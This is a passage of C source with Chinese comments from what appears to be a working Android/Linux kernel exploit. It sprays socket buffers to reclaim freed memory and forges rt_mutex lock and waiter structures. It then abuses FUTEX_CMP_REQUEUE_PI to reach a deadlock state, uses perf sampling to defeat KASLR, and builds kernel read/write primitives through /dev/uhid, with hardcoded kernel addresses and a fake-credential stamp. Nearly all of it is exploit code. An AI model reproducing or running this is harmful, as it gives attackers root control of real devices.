      static int rvs[NSOCK][2];
      int sndbuf = 1<<20;
      for (int k = 0; k < NSOCK; k++) {
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, rvs[k]) != 0) { rvs[k][0]=rvs[k][1]=-1; continue; }
        setsockopt(rvs[k][0], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof sndbuf);
      }
      printf("SOCKETS_READY Slab=%ld\n", meminfo_kb("Slab")); fflush(stdout);

      if (memfd_leak >= 0) { close(memfd_leak);
        printf("AFTER_CLOSE_LEAK Slab=%ld\n", meminfo_kb("Slab")); fflush(stdout); }
      close(pcp[0]); close(pcp[1]);

      /* ---- 回收：紧贴着释放，不做任何 yield ---- */
      int sent_tot = 0, partial = 0; ssize_t min_sent = -1, max_sent = 0;
      for (int k = 0; k < NSOCK; k++) {
        if (rvs[k][0] < 0) continue;
        for (int i = 0; i < NSEND; i++) {
          ssize_t sr = send(rvs[k][0], skb, sizeof skb, MSG_DONTWAIT);
          if (sr == (ssize_t)sizeof skb) { sent_tot++; if (min_sent < 0 || sr < min_sent) min_sent = sr; }
          else { if (sr > 0) { partial++; if (max_sent < sr) max_sent = sr; } break; }
        }
      }
      printf("RECLAIM_SENT=%d partial=%d min=%ld max=%ld (NSOCK=%d x NSEND=%d, want=%zu)\n", sent_tot, partial, (long)min_sent, (long)max_sent, NSOCK, NSEND, sizeof skb); fflush(stdout);
      printf("AFTER_RECLAIM MemFree=%ld Slab=%ld\n", memfree_kb(), meminfo_kb("Slab")); fflush(stdout);
      printf("RECLAIM done lock=0x%llx w0=0x%llx\\n",
             (unsigned long long)fake_lock, (unsigned long long)fake_w0); fflush(stdout);
      printf("base=0x%llx lock=0x%llx\\n",
             (unsigned long long)base, (unsigned long long)fake_lock); fflush(stdout);
      goto have_page;
    }
    return 1;
  }
have_page:;
  /* ★ 直接基于 KernelSnitch 给出的 mm_struct 地址：
   *   mm+0x00 mmap=0, mm+0x08 mm_rb=0
   *   mm+0x70 = 0                 → fake_lock+0x00 = wait_lock = 0 ✓
   *   mm+0x78 = &mmlist           → fake_lock+0x08 = rb_root ✓
   *   mm+0x80 = &mmlist           → fake_lock+0x10 = rb_leftmost = 合法指针 ✓
   *   mm+0x88 = 0                 → fake_lock+0x18 = owner = 0 ✓
   */
  /* 已在上面的 reclaim 段设置 fake_lock/fake_w0（参考顺序） */
  printf("base=0x%llx lock=0x%llx w0=0x%llx\n",
    (unsigned long long)base,(unsigned long long)fake_lock,(unsigned long long)fake_w0); fflush(stdout);
  /* payload：LOCK 段 + W0 段 */
  static char buf[SKB_SEND];
  for (int off=0; off+W0_OFF+0x80 < SKB_SEND; off+=32768){
    unsigned char *p=(unsigned char*)buf+off;
    *(uint64_t*)(p+LOCK_OFF+0x00)=0;          /* wait_lock */
    *(uint64_t*)(p+LOCK_OFF+0x08)=fake_w0;    /* waiters.rb_node */
    *(uint64_t*)(p+LOCK_OFF+0x10)=fake_w0;    /* rb_leftmost */
    *(uint64_t*)(p+LOCK_OFF+0x18)=0;          /* owner=NULL */
    /* ★ 坑3: 伪造 waiter (w0) 的 prio 写 1000（超级不优），
     *   保证我们的 W(prio=120) 永远是 top waiter → 触发 [11] 分支 */
    *(uint64_t*)(p+W0_OFF+0x00)=1;            /* w0.__rb_parent_color = 1 (black, no parent) */
    *(uint64_t*)(p+W0_OFF+0x08)=0;
    *(uint64_t*)(p+W0_OFF+0x10)=0;
    *(uint64_t*)(p+W0_OFF+0x30)=0;            /* w0.task = NULL */
    *(uint64_t*)(p+W0_OFF+0x38)=fake_lock;    /* w0.lock = fake_lock */
    *(uint64_t*)(p+W0_OFF+0x40)=1000;         /* ★★ w0.prio = 1000 */
    *(uint64_t*)(p+W0_OFF+0x00)=1;            /* fake_waiter 黑节点 */
    *(uint64_t*)(p+W0_OFF+0x08)=0;
    *(uint64_t*)(p+W0_OFF+0x10)=0;
    *(uint64_t*)(p+W0_OFF+0x38)=fake_lock;    /* fake_waiter->lock */
  }
  /* ★ 旧的 2000 次 DGRAM 喷溅已删除：它会在正确的 reclaim 之后
   *   用旧 buf 的内容重新覆盖我们刚回收的页。 */
  printf("sprayed=0 (old spray disabled, using reference reclaim)\n"); fflush(stdout);
  /* EDEADLK */
  /* v2.23: 对齐 Y7s —— f_* 用普通 static 存储（BSS，私有匿名页），不用 mmap(MAP_SHARED) */
  { static uint32_t f_target_v, f_wait_v, f_chain_v;
    f_target = &f_target_v; f_wait = &f_wait_v; f_chain = &f_chain_v;
    f_target_v = f_wait_v = f_chain_v = 0; }
  pthread_t tw,to;
  /* ★ 启动 scratch 线程（提供 dummy），由 main 测量其栈底 */
  {
    pthread_t ts;
    pthread_create(&ts, NULL, scratch_min, NULL);
    { int w=0; while(!g_scm.ready && w<5000){ usleep(1000); w++; } }
    int tid = g_scm.tid;
    uint64_t base = 0;
    for (int attempt = 0; attempt < 4 && base == 0; attempt++) {
      if (perf_setup(tid) != 0) { usleep(5000); continue; }
      g_scm.cmd = 1;
      { int w2=0; while (g_scm.cmd != 3 && w2 < 500) { usleep(1000); w2++; } }
      usleep(10000);
      uint64_t b = perf_stack_base(tid);
      perf_close();
      if (b >= 0xffffff8010000000ULL && b < 0xffffffc000000000ULL) base = b;
    }
    g_dwin = base + 0x3CB0;
    printf("SCRATCH_MIN tid=%d base=%#llx win=%#llx\n", tid,
           (unsigned long long)base, (unsigned long long)g_dwin); fflush(stdout);
    g_scm.cmd = 2;
  }
  pthread_create(&tw,NULL,waiter_thread,NULL);
  pthread_create(&to,NULL,owner_thread,NULL);
  while(!waiter_waiting||!owner_started) usleep(1000);
  /* ★ 必须等 owner_thread 真正阻塞在 f_chain 上，否则 requeue 成不了环 */
  { int k; char wcbuf[128];
    for (k = 0; k < 3000; k++) {
      char pp[128]; wcbuf[0] = 0;
      snprintf(pp, sizeof pp, "/proc/self/task/%d/wchan", owner_tid);
      FILE *f = fopen(pp, "r");
      if (f) { if (fgets(wcbuf, sizeof wcbuf, f)) { char *nl=strchr(wcbuf,'\n'); if(nl)*nl=0; } fclose(f); }
      if (wcbuf[0] && strcmp(wcbuf, "0") != 0) break;
      usleep(1000);
    }
    printf("OWNER_WCHAN=%s (waited %d ms)\n", wcbuf, k);
    fflush(stdout);
    usleep(50000);   /* ★ 让 A 稳定停在 f_chain 的 rt_mutex 等待上 */
  }
  { int w = 0; while (!waiter_sampled && w < 20000) { usleep(1000); w++; } }
  {   /* ★ perf 采样得到 stack_base → W = stack_base + 0x3CE0 */
      uint64_t sb = perf_stack_base(waiter_tid);
      uint64_t rb = perf_raw_sp(waiter_tid);        /* ★ 原始 SP，用于标定 K */
      if (sb) {
        g_W = sb + 0x3CE0ULL;
        if (rb) { g_K = (long)((sb + 0x3CB0ULL) - rb);
          printf("CALIB K=%#lx masked=%#llx raw=%#llx\n",
                 (unsigned long)g_K,(unsigned long long)sb,(unsigned long long)rb); fflush(stdout); }
        printf("PERF stack_base=%#llx  W=%#llx\n",
               (unsigned long long)sb, (unsigned long long)g_W);
        g_ksp_ok = 1; printf("KSP ok=1 (stack-probe handshake)\n"); fflush(stdout);
        { uint64_t sl = perf_compute_slide();
          { const char *sv = getenv("KS_SLIDE");
            if (sv) { uint64_t ov = strtoull(sv,0,0);
              printf("SLIDE-OVERRIDE=%#llx (perf gave %#llx)\n",
                     (unsigned long long)ov,(unsigned long long)sl); fflush(stdout);
              sl = ov; } }
          /* ★★★ 参照 Y7s 参考实现的 stop-line：
             如果 slide 未解析成功（perf 没有给出可信结果），
             必须在任何链触发之前直接退出，绝不带着错误地址去触发链。*/
          if (sl == 0) {
            printf("KASLR-UNRESOLVED-ABORT (perf 无可信结果，未触发链)\n"); fflush(stdout);
            _exit(97);
          }
          /* ★ 最小实验：写 *(misc_list.next) = g_dwin（一个有效指针） */
          g_sel   = 0xffffff800a57a558ULL + sl;   /* &misc_list.head.next */
          if (getenv("KS_MLSAVE") && !getenv("KS_NOMLSAVE_EARLY")) { int _rn = br_kread(g_sel, &g_ms_next, 8); int _rp = br_kread(g_sel + 8, &g_ms_prev, 8); g_ms_have = 1;
            printf("FINM mlsave next=%#llx(r=%d) prev=%#llx(r=%d)\n", (unsigned long long)g_ms_next, _rn, (unsigned long long)g_ms_prev, _rp); fflush(stdout); }
          g_misclist = g_sel;
          g_sel_slide = sl;
          g_uhid_slot = 0xffffff800a610c88ULL + sl;
          { uint64_t _fo = 0; int _fr = br_kread(g_uhid_slot, &_fo, 8); g_uhid_fops_orig = _fo; if (getenv("KS_EARLYFOPS")) { printf("EARLYFOPS uhid_slot=%#llx fo=%#llx r=%d\n", (unsigned long long)g_uhid_slot, (unsigned long long)_fo, _fr); fflush(stdout); } }
          if (getenv("KS_PRERESTORE")) { int _lr = br_kread(g_uhid_slot + 0x18, &g_uhid_lnext, 8); g_uhid_lnext_ok = (_lr == 8); printf("FINM lnext save=%#llx r=%d\n", (unsigned long long)g_uhid_lnext, _lr); fflush(stdout); }
          g_bootid_data = 0xffffff800a57a328ULL + sl;  /* boot_id ctl_table.data */
          { const char *bd = getenv("KS_BOOTID_DATA");
            if (bd) { uint64_t bv = strtoull(bd,0,0);
              printf("BOOTID-DATA=%#llx (was %#llx)\n",
                     (unsigned long long)bv,(unsigned long long)g_bootid_data);
              fflush(stdout); g_bootid_data = bv; } }
          g_init_task   = 0xffffff800a4cd900ULL + sl;  /* init_task */
          if (getenv("KS_MISC1")) { g_br_target = g_init_task + 0x638ULL; g_br_size = 0x200; }
          { const char *mn = getenv("KS_MISC_NEXT"); if (mn) g_br_next = strtoull(mn,0,0); }
          { const char *rt = getenv("KS_READ");
            /* ★ 读目标 = 静态地址 + slide（默认 init_task+comm = "swapper"）*/
            if (g_use_mm && !getenv("KS_NOMO")) { /* 保持 main 设的 mm+off */ }
            else if (rt && !strcmp(rt, "ZERO")) g_read_target = 0;
            else if (rt && !strncmp(rt, "RAW:", 4)) g_read_target = strtoull(rt+4,0,0);
            else if (!g_use_mm || getenv("KS_NOMO")) g_read_target = (rt ? strtoull(rt,0,0) : 0xffffff800a4cd8b8ULL) + sl;
            if (g_cs_win) { const char *ro = getenv("KS_READOFF");
              g_read_target = g_cs_win + (ro ? strtoull(ro,0,0) : 0);   /* ★ cred-stamp 同 run 读回 W 验证 */
              printf("CREDSTAMP-READBACK target=%#llx\n", (unsigned long long)g_read_target); fflush(stdout); } }
          printf("UHID slot=%#llx\n",(unsigned long long)g_uhid_slot); fflush(stdout);
          g_child = g_dwin;                        /* 写出的值 = scratch 窗口 */
          printf("MINEXP misc_list=%#llx R=%#llx\n",
                 (unsigned long long)g_sel, (unsigned long long)g_child); fflush(stdout);
          g_minor = 255;
          printf("PERF misc_list=%#llx minor=%u\n",
                 (unsigned long long)g_sel, g_minor);
          fflush(stdout);
        }
      } else {
        printf("PERF failed to sample waiter_tid=%d -- aborting (g_W=0)\n", waiter_tid);
        fflush(stdout);
        return 1;          /* ★ g_W==0 时绝不能触发链：word13 会写成 -0x30 */
      }
      fflush(stdout);
  }
  usleep(100000);
  {   /* ★ 验证每个线程的 wchan（阻塞在哪个内核函数） */
      DIR *d = opendir("/proc/self/task");
      struct dirent *de;
      int shown = 0;
      while (d && (de = readdir(d)) && shown < 8) {
        if (de->d_name[0] == '.') continue;
        char pg[128]; char wc[128] = "-";
        snprintf(pg, sizeof pg, "/proc/self/task/%s/wchan", de->d_name);
        FILE *wf = fopen(pg, "r");
        if (wf) { if (fgets(wc, sizeof wc, wf)) { char *nl=strchr(wc,'\n'); if(nl)*nl=0; } fclose(wf); }
        char st[128] = "-";
        snprintf(pg, sizeof pg, "/proc/self/task/%s/stat", de->d_name);
        FILE *sf = fopen(pg, "r");
        if (sf) { if (fgets(st, sizeof st, sf)) { char *p2 = strrchr(st, ')'); if (p2 && p2[1]==' ') memmove(st, p2+2, strlen(p2+2)+1); } fclose(sf); }
        printf("TID %s state=[%.2s] wchan=%s\n", de->d_name, st, wc); fflush(stdout);
        shown++;
      }
      if (d) closedir(d);
  }
  if (pipe(g_scpipe) != 0) { perror("scpipe"); }
  if (getenv("KS_NOSC")) {
    printf("KS_NOSC: 跳过 scratch 线程（二分实验）\n"); fflush(stdout);
    goto skip_scratch;
  }
  /* ★ 等 slide 就绪后再启动 scratch（它们的 fops 载荷需要 +slide）*/
  { int w=0; while (g_sel_slide == 0 && w < 20000) { usleep(1000); w++; }
    printf("SLIDE-READY %#llx (waited %dms)\n",(unsigned long long)g_sel_slide,w); fflush(stdout); }
  if (getenv("KS_CREDSTAMP")) {
    pthread_t cs; pthread_create(&cs, NULL, cred_stamp_thread, NULL);
    { int w=0; while (!g_cs_ready && w<5000){ usleep(1000); w++; } }
    g_perf_period = 500;
    for (int at = 0; at < 3; at++) {
      if (perf_setup(g_cs_tid) != 0) { usleep(5000); continue; }
      g_cs_cmd = 1;
      { int w=0; while (g_cs_cmd != 2 && w < 4000){ usleep(1000); w++; } }
      usleep(10000);
      { /* ★ 一次合并扫描：base + do_ipv6 帧 SP + tid 过滤直方图 */
        uint64_t fsp = perf_sp_iprange(g_cs_tid,
                         0xffffff8008089240ULL + g_sel_slide,
                         0xffffff8008089800ULL + g_sel_slide);
        uint64_t b = g_cs_base_probe;
        uint64_t rb = 0;
        /* ★ 暂不 perf_close：stamp 后还要再采一次 */
        if (b >= 0xffffff8010000000ULL && b < 0xffffffc000000000ULL) {
          g_cs_win = b + 0x3C00; g_fake_cred = g_cs_win;
          { const char *ro = getenv("KS_READOFF");   /* ★ 覆盖 g_read_target（此处在 1264 的 KS_READ 之后） */
            const char *rt2 = getenv("KS_RDTGT");   /* ★ 绝对目标覆盖（验证读回通道） */
            g_read_target = rt2 ? strtoull(rt2,0,0) : (g_cs_win + (ro ? strtoull(ro,0,0) : 0));
            printf("CREDSTAMP-READBACK target=%#llx\n", (unsigned long long)g_read_target); fflush(stdout); }
          printf("CREDSTAMP tid=%d base=%#llx raw_sp=%#llx doipv6_sp=%#llx win=%#llx (W=base+0x3C00; SP+0x30 should match)\n",
                 g_cs_tid, (unsigned long long)b, (unsigned long long)rb,
                 (unsigned long long)fsp, (unsigned long long)g_cs_win); fflush(stdout);
          { /* ★ 采样 IP 直方图（诊断为什么没有 do_ipv6 样本） */
            uint64_t uv[16]; int uc[16]; int nu = 0;
            for (int i = 0; i < g_nips && i < 512; i++) {
              int k = -1;
              for (int j = 0; j < nu; j++) if (uv[j] == g_ips[i]) { k = j; break; }
              if (k < 0 && nu < 16) { k = nu; uv[k] = g_ips[i]; uc[k] = 0; nu++; }
              if (k >= 0) uc[k]++;
            }
            printf("CSIP nips=%d :", g_nips);
            for (int j = 0; j < nu && j < 6; j++)
              printf(" %#llx/%d", (unsigned long long)uv[j], uc[j]);
            printf("\n"); fflush(stdout);
            for (int j = 0; j < nu; j++)
              printf("  CSIP[%d] ip=%#llx sp? n=%d\n", j, (unsigned long long)uv[j], uc[j]);
            fflush(stdout);
          }
          { int fd = open("/data/local/tmp/cs_dbg.log", O_WRONLY|O_CREAT|O_APPEND, 0644);
            if (fd >= 0) { dprintf(fd, "CS tid=%d base=%#llx raw_sp=%#llx win=%#llx\n", g_cs_tid, (unsigned long long)b, (unsigned long long)rb, (unsigned long long)g_cs_win); close(fd); } }
          break;
        } }
      { int w=0; while (g_cs_cmd != 2 && w < 2000){ usleep(1000); w++; } }
    }
    if (g_cs_win) {
      { const char *bt = getenv("KS_BR_TARGET");   /* ★ 诊断：改桥读目标（STACK / WIN+0x90 / 绝对地址） */
        if (bt) { if (!strcmp(bt,"STACK")) g_br_target = g_cs_win;
                  else if (!strcmp(bt,"WIN+0x90")) g_br_target = g_cs_win + 0x90;
                  else g_br_target = strtoull(bt,0,0);
          printf("BR-TARGET=%#llx\n", (unsigned long long)g_br_target); fflush(stdout); } }
      g_cs_cmd = 3;
      { int w=0; while (g_cs_cmd != 4 && w < 5000){ usleep(1000); w++; } }
      printf("CREDSTAMP stamped win=%#llx rc=%d errno=%d\n",
             (unsigned long long)g_cs_win, g_cs_stamp_rc, g_cs_stamp_errno); fflush(stdout);
      { /* ★ stamp 后再采一次：最终那次调用的 do_ipv6 帧 SP 是否 == W-0x30 */
        uint64_t fsp2 = perf_sp_iprange(g_cs_tid,
                         0xffffff8008089240ULL + g_sel_slide,
                         0xffffff8008089800ULL + g_sel_slide);
        printf("CREDSTAMP stamp-sp=%#llx expect(W-0x30)=%#llx\n",
               (unsigned long long)fsp2, (unsigned long long)(g_cs_win - 0x30)); fflush(stdout);
        perf_close(); }
    } else { perf_close(); printf("CREDSTAMP FAILED (no window)\n"); }
  }
  /* ★ 启动 B(fops) 与 C(miscdevice) 两个 scratch 线程，由 main 测量 */
  {
    pthread_t tb, tc;
    pthread_attr_t at3; pthread_attr_init(&at3);
    pthread_attr_setstacksize(&at3, 0x20000);   /* ★ 固定 128KB，栈底间距可预测 */
    pthread_create(&tb, &at3, scratch_sc2, &g_sB);
    pthread_create(&tc, &at3, scratch_sc2, &g_sC);
    pthread_attr_destroy(&at3);
    struct sc2 *arr[2] = { &g_sB, &g_sC };
    for (int i = 0; i < 2; i++) {
      int w=0; while(!arr[i]->ready && w<5000){ usleep(1000); w++; }
      uint64_t base = 0;
      for (int at2 = 0; at2 < 4 && base == 0; at2++) {
        if (perf_setup(arr[i]->tid) != 0) { usleep(5000); continue; }
        arr[i]->cmd = 1;
        { int w2=0; while (arr[i]->cmd != 3 && w2 < 500) { usleep(1000); w2++; } }
        usleep(10000);
        uint64_t b = perf_stack_base(arr[i]->tid);
        perf_close();
        if (b >= 0xffffff8010000000ULL && b < 0xffffffc000000000ULL) base = b;
      }
      arr[i]->win = base + 0x3CB0;
      printf("SC2 %d tid=%d base=%#llx win=%#llx\n", i, arr[i]->tid,
             (unsigned long long)base, (unsigned long long)arr[i]->win); fflush(stdout);
    }
    g_bwin = g_sB.win; g_cwin = g_sC.win;
    printf("SC2 B=%#llx C=%#llx\n",(unsigned long long)g_bwin,(unsigned long long)g_cwin); fflush(stdout);
    g_sB.cmd = 2; g_sC.cmd = 2;
  }

  skip_scratch:;
  /* ★★★ 参照 Y7s main_y7s.c run_route()：
     最多 32 次 requeue 重试，EDEADLK 视为成功，
     干净的 requeue（ret>0）视为失败并立即放弃。 */
  /* ★ Y7s: requeue 前先等 waiter_waiting（waiter 已到 WAIT_REQUEUE_PI 门口），再 250ms */
  g_arm_go = 1;
  printf("M: go t=%lld\n", now_us()); fflush(stdout);
  { int wq=0; while (!waiter_waiting && wq < 10000) { usleep(1000); wq++; }
    printf("REQUEUE-PRE waiter_waiting=%d waited=%dms\n", waiter_waiting, wq); fflush(stdout); }
  usleep(250000);
  printf("M: req t=%lld\n", now_us()); fflush(stdout);
  printf("M: futexpre fw=%#x ft=%#x fc=%#x\n", *f_wait, *f_target, *f_chain); fflush(stdout);
  long r = -1; int eno = 0; int hit = 0;
  for (int t = 1; t <= 32; t++) {
    errno = 0;
    r = fop(f_wait,FUTEX_CMP_REQUEUE_PI,1,(void*)1,(void*)f_target,0);
    eno = errno;
    if (r < 0 && eno == 35) { hit = 1;
      g_t_hit_us = now_us(); printf("REQUEUE try=%d ret=%ld errno=%d  -> EDEADLK (hit) t=%lld\n",t,r,eno,g_t_hit_us); fflush(stdout);
      requeue_complete = 1;                       /* ★ Y7s：设 requeue_complete 并唤醒 victim */
      fop(f_wait, FUTEX_WAKE, 1, NULL, NULL, 0);
      break; }
    if (r > 0) {
      printf("REQUEUE try=%d ret=%ld  -> clean requeue (fail, stop)\n",t,r); fflush(stdout);
      break; }
    /* ★ ret==0 && errno==0 = 干净成功但没移动任何等待者：
       这是可安全重试的瞬态（waiter 可能还没进入阻塞），
       原逻辑会立刻 give up，导致约一半的运行被浪费 */
    if (r == 0 && eno == 0) {
      usleep(5000); continue; }   /* Y7s: 5ms */
    if (eno != 11 && eno != 110) {
      printf("REQUEUE try=%d ret=%ld errno=%d -> give up\n",t,r,eno); fflush(stdout);
      break; }
    usleep(5000);
  }
  printf("M: futexpost fw=%#x ft=%#x fc=%#x hit=%d r=%ld eno=%d\n", *f_wait, *f_target, *f_chain, hit, r, eno); fflush(stdout);
  if (hit) {
    r = -1; eno = 35; errno = 35;   /* ★ 必须同时设置 errno，后续判断用的是 errno */
    /* 参照 Y7s 尝试唤醒 waiter；但本机返回 EINVAL(22) 且会覆盖 errno，
       所以先保存/恢复 errno，且失败不视为致命 */
    { int se = errno;
      long wr = fop(f_wait, 1 /* FUTEX_WAKE */, 1, (void*)0, (void*)0, 0);
      int we = errno;
      printf("WAKE waiter ret=%ld errno=%d\n", wr, we); fflush(stdout);
      errno = se;   /* ★ 恢复，避免把 EDEADLK 状态覆盖成 EINVAL ✗ */
    }
  }
  if (!getenv("KS_EARLYBR")) { printf("REQUEUE done hit=%d ret=%ld errno=%d\n",hit,r,eno); fflush(stdout); }   /* v1.17: 少一次 write syscall，缩短 erase→stamp 窗口 */
  { const char *liveness = getenv("KS_LIVE");
    if (liveness && !(r == -1 && errno == 35)) {
      printf("ARMING-FAILED (ret=%ld errno=%d) -- 本次运行无效\n", r, errno); fflush(stdout);
      goto have_verdict;
    } else if (liveness) {
      if (!getenv("KS_EARLYBR")) { printf("ARMING-OK (EDEADLK)\n"); fflush(stdout); }
    } }
  done_edeadlk=1; g_br_done=1;   /* v2.21: 唤醒 waiter 的零 syscall 自旋 */
  /* ★ KS_EARLYBR：ARMED-WAIT 之前先开桥并 stamp 一次（image 自愈，关掉坏链窗口） */
  if (getenv("KS_EARLYBR")) {
    /* ★ 对齐 Y7s：geo gate —— 几何不合法就不进危险窗口 */
    { int geo_ok = (g_W >= 0xffffff8000000000ULL && g_W < 0xffffffc000000000ULL)
                && ((g_uhid_slot >> 48) == 0xffff) && ((g_sel >> 48) == 0xffff);
      printf("GEO gate: W=%#llx uhid=%#llx sel=%#llx ok=%d\n", (unsigned long long)g_W, (unsigned long long)g_uhid_slot, (unsigned long long)g_sel, geo_ok); fflush(stdout);
    if (getenv("KS_MLSAVE")) { uint64_t _mn = 0, _mp = 0; int _r1 = br_kread(g_sel, &_mn, 8); int _r2 = br_kread(g_sel + 8, &_mp, 8);
      printf("FINM mlnow next=%#llx(r=%d) prev=%#llx(r=%d)\n", (unsigned long long)_mn, _r1, (unsigned long long)_mp, _r2); fflush(stdout); }
      if (!geo_ok) { printf("GEO gate failed — no bridge (abort)\n"); fflush(stdout); return 3; } }
    long long _to0 = now_us();
    int fd0 = open(getenv("KS_ION")?"/dev/ion":"/dev/uhid", O_RDWR);
    if (fd0 >= 0) { int _bhi = fcntl(fd0, F_DUPFD, 500); if (_bhi >= 0) { close(fd0); fd0 = _bhi; } }
    long long _to1 = now_us();
    int st0 = -1;   /* ★ open 与 stamp 之间不放 printf（写 syscall 会拉长窗口） */
    if (fd0 >= 0) { g_br_fd = fd0; st0 = br_stamp(0, pst_tgt(), 4); }
    g_open_us = _to1-_to0;   /* v1.23 */
    (void)_to1;
    printf("EARLY-BR open fd=%d errno=%d stamp=%d %s gap=%lld us [open=%lld cmd=%lld paused=%lld]\n", fd0, errno, st0, st0==0?"ok (window healed)":"fail", g_t_hit_us? (now_us()-g_t_hit_us):-1, g_open_us, g_cmd_us, g_paused_us); fflush(stdout);
    if (st0 != 0 || g_stamp_done != 1) { printf("g_stamp_done=%d — stamp fail, abort (no bridge)\n", g_stamp_done); fflush(stdout); return 3; }   /* ★ Y7s: sd!=1 → abort */
    if (getenv("KS_MLSAVE")) { uint64_t _mn=0,_mp=0; int _r1=br_kread(g_sel,&_mn,8); int _r2=br_kread(g_sel+8,&_mp,8); printf("FINM mlsave2 r1=%d r2=%d next=%#llx prev=%#llx\n", _r1, _r2, (unsigned long long)_mn, (unsigned long long)_mp); fflush(stdout); if (_r1==8 && _r2==8 && (_mn>>48)==0xffff && (_mp>>48)==0xffff) { g_ms_next=_mn; g_ms_prev=_mp; g_ms_have=1; } }
    { uint64_t _fo = 0; int _fr = br_kread(g_uhid_slot, &_fo, 8); if (_fr > 0) g_uhid_fops_orig = _fo; if (getenv("KS_EARLYFOPS2")) { printf("EARLYFOPS2 uhid_slot=%#llx fo=%#llx r=%d\n", (unsigned long long)g_uhid_slot, (unsigned long long)_fo, _fr); fflush(stdout); } }
    if (getenv("KS_WSTAMP")) {   /* ★ v2.3: 验证 waiter 的 setsockopt 拷贝落点（候选 C） */
      const char *wc = getenv("KS_WCOFF"); uint64_t C = g_W - (wc ? strtoull(wc,0,0) : 0x90);   /* v2.27: 与 v2.26 一致，默认 0xF0 */
      uint64_t v0=0,v1=0; int r0=br_bid_k(C, 4, &v0); int r1=br_bid_k(C+0x10, 4, &v1);
      printf("CVERIFY C=%#llx minor=%#llx(r=%d) fops=%#llx(r=%d) expect minor=239 fops=C+0x20=%#llx\n", (unsigned long long)C, (unsigned long long)v0, r0, (unsigned long long)v1, r1, (unsigned long long)(C+0x20)); fflush(stdout); }
  }
  { int w=0; while(!armed && w<8000){ usleep(1000); w++; if ((w % 2000)==0) { printf("ARMED-WAIT w=%d armed=%d\n", w, armed); fflush(stdout); } }
    printf("ARMED-WAIT-DONE w=%d armed=%d\n", w, armed); fflush(stdout);
    if (!armed) { printf("STOP-LINE: waiter never armed (forged=%d) — abort, no stamp\n", forged); fflush(stdout); _exit(90); } }
  printf("forged=%d armed=%d\n",forged,armed); fflush(stdout);
  {   /* ★ 验证 waiter 线程现在阻塞在 pselect6（进内核了） */
      char pg[128]; char wc[128] = "-";
      snprintf(pg, sizeof pg, "/proc/self/task/%d/wchan", waiter_tid);
      FILE *wf = fopen(pg, "r");
      if (wf) { if (fgets(wc, sizeof wc, wf)) { char *nl=strchr(wc,'\n'); if(nl)*nl=0; } fclose(wf); }
      printf("WAITER_WCHAN=%s\n", wc); fflush(stdout);
  }
  usleep(300000);
  if (getenv("KS_PSELPROBE")) {   /* v2.34: 采样 pselect 的 SP，确认 bits=SP+0x50 是否 = g_W-0x30 */
    if (perf_setup(waiter_tid) == 0) {
      uint64_t sp = (getenv("KS_PSELPROBE2") ? perf_sp_iprange(waiter_tid, 0, 0)
                                             : perf_sp_iprange(waiter_tid, 0xffffff8008484ec4ULL + g_sel_slide, 0xffffff8008485300ULL + g_sel_slide));
      printf("PSELPROBE tid=%d SP=%#llx bits=SP+0x50=%#llx (expect g_W-0x30=%#llx)\n", waiter_tid,
             (unsigned long long)sp, (unsigned long long)(sp+0x50), (unsigned long long)(g_W-0x30)); fflush(stdout);
    } else printf("PSELPROBE perf_setup fail\n");
  }
  struct sched_attr_k at;
  for (int st = 0; st < 2; st++) {
    printf("FINM stage-loop enter st=%d (armed=%d waiting=%d)\n", st, armed, waiter_waiting); fflush(stdout);
    { int w=0; while (!waiter_waiting && !armed && w < 30000) { usleep(1000); w++; }
      printf("WAIT-ARMED stage=%d armed=%d waiting=%d waited=%dms\n", st, armed, waiter_waiting, w); fflush(stdout); }
    usleep(200000);
    if (st == 0 && !getenv("KS_NOELECT")) {
      pthread_t et;
      if (pthread_create(&et, NULL, elect_thread, NULL) == 0)
        printf("ELECT-THREAD created (becomes tail)\n");
      fflush(stdout);
    }
    if (getenv("KS_EARLYBR")) {   /* ★ 进 stage 前先 heal（防上一段留下的坏窗口） */
      if (g_br_fd >= 0 && br_stamp(0, pst_tgt(), 4) == 0) { printf("PRE-TRIGGER-HEAL st=%d ok\n", st); fflush(stdout); }
    }
    printf("TRIGGER stage=%d armed=%d\n", st, armed); fflush(stdout);
    if (getenv("KS_EARLYBR")) {   /* ★ st 循环里每次 TRIGGER 后也 heal 一次（防第二次 trigger 重开窗口） */
      if (g_br_fd >= 0 && br_stamp(0, pst_tgt(), 4) == 0) { if (!getenv("KS_NOPRINT")) { printf("STAGE-HEAL st=%d ok\n", st); fflush(stdout); } }
      else { if (!getenv("KS_NOPRINT")) { printf("STAGE-HEAL st=%d fail\n", st); fflush(stdout); } }
    }
    if (st == 1 && !getenv("KS_CHAIN")) { printf("STAGE1 不触发链\n"); fflush(stdout); }
    if (getenv("KS_DELAYTRIG")) usleep(atoi(getenv("KS_DELAYTRIG")) * 1000);   /* v2.55: 延迟触发（判定 2 是否随时间出现） */
    if (getenv("KS_DUMP")) {   /* v2.27: 触发前 dump waiter/lock 相关字段（br_bid_k 读） */
      const char *wc = getenv("KS_WCOFF"); uint64_t C = g_W - (wc ? strtoull(wc,0,0) : 0x90);
      uint64_t bits = g_W - 0x30; uint64_t v;
      v=0; br_bid_k(C+0x30,4,&v); printf("DUMP C+0x30(minor)=%#llx\n",(unsigned long long)v);
      v=0; br_bid_k(C+0xF0,8,&v); printf("DUMP img+0xF0(parent_color)=%#llx\n",(unsigned long long)v);
      v=0; br_bid_k(C+0xF8,8,&v); printf("DUMP img+0xF8(rb_right=R)=%#llx\n",(unsigned long long)v);
      v=0; br_bid_k(bits+0x10,8,&v); printf("DUMP lock+0x10(rb_leftmost)=%#llx\n",(unsigned long long)v);
      v=0; br_bid_k(bits+0x18,8,&v); printf("DUMP lock+0x18(owner)=%#llx\n",(unsigned long long)v);
      v=0; br_bid_k(g_W+0x30,8,&v); printf("DUMP W+0x30(task)=%#llx\n",(unsigned long long)v);
      v=0; br_bid_k(g_W+0x38,8,&v); printf("DUMP W+0x38(lock)=%#llx\n",(unsigned long long)v);
      v=0; br_bid_k(g_W+0x40,4,&v); printf("DUMP W+0x40(prio)=%#llx\n",(unsigned long long)v);
      fflush(stdout);
    }
    if (getenv("KS_SCHED_NORMAL")) {   /* v2.28: 照 Y7s —— sched_setattr(victim, NORMAL n0) = walk consume */
      if (getenv("KS_SCHED_NORMAL2")) {   /* v2.31: 先把 victim 设 SCHED_BATCH（stamp 之后），再 NORMAL n0 */
        memset(&at,0,sizeof at); at.size=sizeof at; at.sched_policy=3; at.sched_nice=0; errno=0;
